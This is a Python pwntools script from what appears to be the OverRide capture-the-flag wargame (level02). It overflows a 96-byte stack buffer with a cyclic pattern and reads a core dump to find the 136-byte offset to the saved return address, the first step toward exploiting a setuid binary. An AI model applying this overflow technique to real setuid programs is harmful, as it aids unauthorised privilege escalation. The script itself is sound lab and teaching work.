#!/usr/bin/env python3
# =============================================================================
# OverRide - level02 (finn)  --  offset finder
# =============================================================================
# Measures "how many junk bytes reach the saved return address (saved RIP)?".
# Don't guess -- measure it with a cyclic pattern + core dump.  Expected: 136.
#
# How it works
#   - cyclic(n, 8) : builds a pattern where every 8-byte chunk is unique.
#   - Overwriting saved RIP with that pattern makes the function's ret jump to a
#     non-canonical address, which crashes immediately (SIGSEGV).
#   - The value the CPU "tried to jump to" (= our pattern chunk) lands in
#     core.fault_addr.  Read fault_addr, NOT RIP: RIP stays on the ret
#     instruction itself (0x401448).
#   - cyclic_find() reverses that chunk back into its position = the offset.
#
# NOTE: for measurement, run a PLAIN copy, not the setuid original.
#   - setuid binaries have core dumps restricted for security (hard to collect).
#   - Finding the offset needs no privilege, so a copy is enough (same layout).
#
# Usage (on the target host, as level02):
#     python3 offset.py
# =============================================================================
import os, shutil, tempfile
from pwn import *

context.update(arch='amd64', os='linux', log_level='info')

SRC = '/home/level02/finn'

# --- prepare a plain (non-setuid) copy for measurement -----------------------
tmp = tempfile.mkdtemp()
COPY = os.path.join(tmp, 'finn_copy')
shutil.copy(SRC, COPY)
os.chmod(COPY, 0o755)          # drop the s-bit -> ordinary executable

# lift the core-dump size limit (same as the shell's `ulimit -c unlimited`).
try:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE,
                       (resource.RLIM_INFINITY, resource.RLIM_INFINITY))
except Exception:
    pass

# --- trigger the crash with a cyclic pattern ---------------------------------
p = process(COPY)
p.recvuntil(b'Request: ')
p.sendline(cyclic(300, n=8))   # overflow well past the 96-byte buffer, into saved RIP
p.wait()                       # crash -> wait for the core dump to be written

# --- recover the offset from the core dump -----------------------------------
core = p.corefile
fault = core.fault_addr
offset = cyclic_find(fault, n=8)

log.info('fault_addr = %#x', fault)     # our pattern chunk (e.g. 0x6161616161616172)
log.info('core RIP   = %#x  (the ret instruction itself, NOT used for the offset)', core.rip)
log.success('OFFSET     = %d', offset)  # -> 136

# cleanup
shutil.rmtree(tmp, ignore_errors=True)
